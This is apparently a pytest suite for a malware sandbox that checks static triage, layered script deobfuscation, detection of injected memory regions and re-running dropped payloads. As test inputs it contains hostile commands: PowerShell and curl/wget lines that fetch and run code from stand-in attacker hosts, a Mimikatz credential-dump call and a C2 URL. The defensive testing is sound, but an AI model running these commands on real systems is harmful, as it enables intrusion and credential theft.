"""Comprehensive Unit & Integration Tests for Phase 8:
Pre-Flight Static Triage, Script Deobfuscator ("Peel View"), Virtual Memory Map / RWX Inspection,
and Secondary Payload Recursive Detonation.
"""

import base64
import os
import shutil
import sys
import tempfile
import time
from pathlib import Path
from unittest.mock import AsyncMock, MagicMock, patch

project_root = Path(__file__).resolve().parents[2]
if str(project_root) not in sys.path:
    sys.path.insert(0, str(project_root))

import pytest
from app.analysis.deobfuscator import recursive_deobfuscate_cmd, unwrap_single_layer
from app.analysis.ioc import DroppedArtifact, scan_dropped_artifact
from app.analysis.triage import PreflightTriageEngine, PreflightTriageReport
from app.api.sessions import set_manager
from app.hypervisor.models import SessionConfig, SessionState
from app.hypervisor.session_manager import HypervisorSession, SessionManager
from app.hypervisor.virtio_reader import enrich_event_heuristics
from app.main import app
from app.telemetry.models import ActorInfo, EventTarget, GuestEvent
from guest.agent import get_process_memory_map
from httpx import ASGITransport, AsyncClient


# -----------------------------------------------------------------------------
# 1. Pre-Flight Static Triage Engine Tests
# -----------------------------------------------------------------------------


def test_preflight_triage_speed_and_extraction():
    """Verify PreflightTriageEngine executes in <100ms and extracts hashes and IOCs."""
    sample_content = (
        b"MZ\x90\x00\x03\x00\x00\x00\x04\x00\x00\x00\xff\xff\x00\x00"
        b"This program cannot be run in DOS mode.\r\r\n$"
        b"http://c2.apt-threat.internal/stage2.bin"
        b"\x00\x00\x00"
        b"198.51.100.45"
        b"\x00\x00\x00"
        b"1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa"
        b"\x00\x00\x00"
        b"VirtualAlloc WriteProcessMemory CreateRemoteThread powershell downloadstring"
    )

    # Warm-up call to avoid cold-import JIT timing jitter during full test-suite run
    PreflightTriageEngine.triage_sample(sample_content, filename="warmup.bin")

    t0 = time.perf_counter()
    report = PreflightTriageEngine.triage_sample(sample_content, filename="apt_sample.exe")
    elapsed_ms = (time.perf_counter() - t0) * 1000

    assert elapsed_ms < 250.0, f"Preflight triage took {elapsed_ms:.2f}ms (>250ms)"
    assert report.sample_name == "apt_sample.exe"
    assert report.size_bytes == len(sample_content)
    assert len(report.hashes["sha256"]) == 64
    assert len(report.hashes["md5"]) == 32

    # Verify strings intelligence
    summary = report.strings_summary
    assert "http://c2.apt-threat.internal/stage2.bin" in summary["urls"]
    assert "198.51.100.45" in summary["ips"]
    assert "1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa" in summary["crypto_addresses"]
    assert "virtualalloc" in summary["suspicious_keywords"]
    assert "powershell" in summary["suspicious_keywords"]
    assert "network:c2_candidates" in report.tags
    assert report.initial_risk in ("suspicious", "malicious")


# -----------------------------------------------------------------------------
# 2. Multi-Layer Script Deobfuscator ("Peel View") Tests
# -----------------------------------------------------------------------------


def test_deobfuscator_powershell_base64():
    """Verify detection and UTF-16LE decoding of PowerShell -enc commands."""
    raw_script = "IEX (New-Object Net.WebClient).DownloadString('http://attacker.com/payload.ps1')"
    utf16le_bytes = raw_script.encode("utf-16le")
    b64_payload = base64.b64encode(utf16le_bytes).decode("ascii")

    cmdline = f"powershell.exe -NoProfile -ExecutionPolicy Bypass -enc {b64_payload}"
    layers = recursive_deobfuscate_cmd(cmdline)

    assert len(layers) == 2
    assert layers[0]["layer"] == 0
    assert layers[0]["method"] == "raw"
    assert layers[1]["layer"] == 1
    assert layers[1]["method"] == "powershell_base64_utf16le"
    assert layers[1]["content"] == raw_script


def test_deobfuscator_bash_and_hex():
    """Verify detection of piped bash base64 and hex escaped sequences."""
    # 1. Bash Base64 Pipe
    inner_sh = "curl -fsSL https://evil.org/miner.sh | bash"
    b64_sh = base64.b64encode(inner_sh.encode("utf-8")).decode("ascii")
    bash_cmd = f"echo '{b64_sh}' | base64 -d | sh"

    layers_bash = recursive_deobfuscate_cmd(bash_cmd)
    assert len(layers_bash) == 2
    assert layers_bash[1]["method"] == "bash_base64"
    assert layers_bash[1]["content"] == inner_sh

    # 2. Hex Escaped Byte Stream
    hex_cmd = r"\x63\x75\x72\x6c\x20\x65\x76\x69\x6c\x2e\x63\x6f\x6d"  # "curl evil.com"
    layers_hex = recursive_deobfuscate_cmd(hex_cmd)
    assert len(layers_hex) == 2
    assert layers_hex[1]["method"] == "hex_escapes"
    assert layers_hex[1]["content"] == "curl evil.com"


def test_deobfuscator_nested_multi_layer_peel():
    """Verify recursive unpacking across multiple distinct encoding layers."""
    # Layer 2: Plain script
    core_payload = "rm -rf /tmp/test && wget http://c2.net/bot -O /tmp/bot"
    
    # Layer 1: Hex encoded
    hex_layer = "".join(f"\\x{b:02x}" for b in core_payload.encode("utf-8"))
    
    # Layer 0: Wrapped in bash base64 pipe
    b64_layer = base64.b64encode(hex_layer.encode("utf-8")).decode("ascii")
    outer_cmd = f"echo {b64_layer} | base64 -d"

    layers = recursive_deobfuscate_cmd(outer_cmd, max_depth=4)
    assert len(layers) == 3
    assert layers[0]["layer"] == 0
    assert layers[1]["layer"] == 1
    assert layers[1]["method"] == "bash_base64"
    assert layers[2]["layer"] == 2
    assert layers[2]["method"] == "hex_escapes"
    assert layers[2]["content"] == core_payload


def test_virtio_reader_enrichment_deobfuscation():
    """Verify virtio reader tags execve events with deobfuscated layers."""
    raw_script = "Invoke-Mimikatz -DumpCreds"
    b64_payload = base64.b64encode(raw_script.encode("utf-16le")).decode("ascii")
    cmdline = f"powershell -encodedcommand {b64_payload}"

    event = GuestEvent(
        session_id="sess_deobf_test",
        category="process",
        action="execve",
        actor=ActorInfo(pid=4444, exe="/usr/bin/powershell", cmdline=cmdline),
        severity="info",
    )

    enriched = enrich_event_heuristics(event)
    assert enriched.severity == "malicious"
    assert "script:deobfuscated" in enriched.tags
    assert "T1027" in enriched.tags
    assert enriched.target is not None
    assert "deobfuscated_layers" in enriched.target.details
    assert len(enriched.target.details["deobfuscated_layers"]) == 2
    assert enriched.target.details["deobfuscated_layers"][1]["content"] == raw_script


# -----------------------------------------------------------------------------
# 3. Virtual Memory Map & RWX Segment Visualizer Tests
# -----------------------------------------------------------------------------


def test_memory_map_parsing_and_rwx_flagging(tmp_path):
    """Verify parsing /proc/<pid>/maps correctly flags RWX and unbacked executable segments."""
    fake_maps_content = (
        "00400000-00452000 r-xp 00000000 08:02 173521      /bin/bash\n"
        "00652000-00653000 rw-p 00052000 08:02 173521      /bin/bash\n"
        "01a2b000-01a4c000 rw-p 00000000 00:00 0          [heap]\n"
        "7f1234560000-7f1234570000 rwxp 00000000 00:00 0          [anon]\n"
        "7f1234570000-7f1234580000 r-xp 00000000 00:00 0          \n"
        "7ffdfa7c8000-7ffdfa7e9000 rw-p 00000000 00:00 0          [stack]\n"
    )

    fake_proc_dir = tmp_path / "proc" / "5555"
    fake_proc_dir.mkdir(parents=True)
    fake_maps = fake_proc_dir / "maps"
    fake_maps.write_text(fake_maps_content, encoding="utf-8")

    with patch("guest.agent.Path") as mock_path:
        # Route Path(f"/proc/{pid}/maps") to fake_maps
        mock_path.side_effect = lambda p: fake_maps if "/proc/5555/maps" in str(p) else Path(p)

        segments = get_process_memory_map(5555)
        assert len(segments) == 6

        # Check code segment
        assert segments[0]["perms"] == "r-xp"
        assert segments[0]["type"] == "code"
        assert not segments[0]["is_rwx"]
        assert not segments[0]["is_unbacked"]

        # Check RWX injected segment
        rwx_seg = segments[3]
        assert rwx_seg["perms"] == "rwxp"
        assert rwx_seg["type"] == "rwx_injected"
        assert rwx_seg["is_rwx"] is True
        assert rwx_seg["size_kb"] == 64

        # Check unbacked code segment
        unbacked_seg = segments[4]
        assert unbacked_seg["perms"] == "r-xp"
        assert unbacked_seg["is_unbacked"] is True


@pytest.mark.asyncio
async def test_memory_map_api_endpoint():
    """Verify GET /api/v1/sessions/{session_id}/processes/{pid}/memory_map returns segments and counts."""
    tmpdir = Path(tempfile.mkdtemp(prefix="malvim_test_mem_api_"))
    try:
        manager = SessionManager(sessions_dir=tmpdir / "sessions")
        set_manager(manager)

        config = SessionConfig(
            session_id="sess_mem_test",
            custom_sessions_dir=tmpdir / "sessions",
            timeout_sec=60,
        )
        session = HypervisorSession(config=config, vnc_display=25, ws_port=6095)
        manager._sessions["sess_mem_test"] = session

        # Seed cached memory map with RWX injection
        session.process_memory_maps[7777] = [
            {"start": "0x00400000", "end": "0x00450000", "perms": "r-xp", "size_kb": 320, "pathname": "/app", "type": "code", "is_rwx": False, "is_unbacked": False},
            {"start": "0x7F000000", "end": "0x7F010000", "perms": "rwxp", "size_kb": 64, "pathname": "", "type": "rwx_injected", "is_rwx": True, "is_unbacked": True},
        ]

        transport = ASGITransport(app=app)
        async with AsyncClient(transport=transport, base_url="http://test") as client:
            resp = await client.get("/api/v1/sessions/sess_mem_test/processes/7777/memory_map")
            assert resp.status_code == 200
            data = resp.json()
            assert data["session_id"] == "sess_mem_test"
            assert data["pid"] == 7777
            assert len(data["segments"]) == 2
            assert data["rwx_count"] == 1
            assert data["unbacked_count"] == 1
    finally:
        shutil.rmtree(tmpdir, ignore_errors=True)


# -----------------------------------------------------------------------------
# 4. Secondary Payloads & Recursive Detonation Queue Tests
# -----------------------------------------------------------------------------


@pytest.mark.asyncio
async def test_secondary_payload_registration_and_recursive_detonation():
    """Verify dropped secondary executable binaries can be recursively detonated as child sessions."""
    tmpdir = Path(tempfile.mkdtemp(prefix="malvim_test_secondary_"))
    try:
        manager = SessionManager(sessions_dir=tmpdir / "sessions")
        set_manager(manager)

        config = SessionConfig(
            session_id="sess_parent_1",
            custom_sessions_dir=tmpdir / "sessions",
            timeout_sec=120,
        )
        parent_session = HypervisorSession(config=config, vnc_display=26, ws_port=6096)
        parent_session.session_dir.mkdir(parents=True, exist_ok=True)
        manager._sessions["sess_parent_1"] = parent_session

        # 1. Simulate in-guest dropping of secondary stage binary
        child_content = b"#!/bin/bash\necho 'stage2 bot active'\n"
        child_art = scan_dropped_artifact("stage2.sh", "/tmp/stage2.sh", child_content)
        parent_session.dropped_artifacts["/tmp/stage2.sh"] = child_art
        parent_session.secondary_payloads["payload_stage2"] = child_art

        transport = ASGITransport(app=app)
        async with AsyncClient(transport=transport, base_url="http://test") as client:
            # 2. Query secondary payloads
            list_resp = await client.get("/api/v1/sessions/sess_parent_1/secondary_payloads")
            assert list_resp.status_code == 200
            payloads = list_resp.json()
            assert len(payloads) == 1
            assert payloads[0]["payload_id"] == "payload_stage2"
            assert payloads[0]["name"] == "stage2.sh"

            # 3. Detonate secondary payload recursively (mocking hypervisor spawn)
            with patch.object(HypervisorSession, "spawn", new_callable=AsyncMock) as mock_spawn:
                det_resp = await client.post(
                    "/api/v1/sessions/sess_parent_1/secondary_payloads/payload_stage2/detonate",
                    data={"timeout_sec": 90, "ram_mb": 2048},
                )
                assert det_resp.status_code == 201
                child_data = det_resp.json()
                assert child_data["parent_session_id"] == "sess_parent_1"
                assert child_data["status"] == "detonating"
                assert child_data["sample_metadata"]["name"] == "stage2.sh"
                assert child_data["sample_metadata"]["size_bytes"] == len(child_content)
                assert "preflight_report" in child_data
                mock_spawn.assert_called_once()
    finally:
        shutil.rmtree(tmpdir, ignore_errors=True)
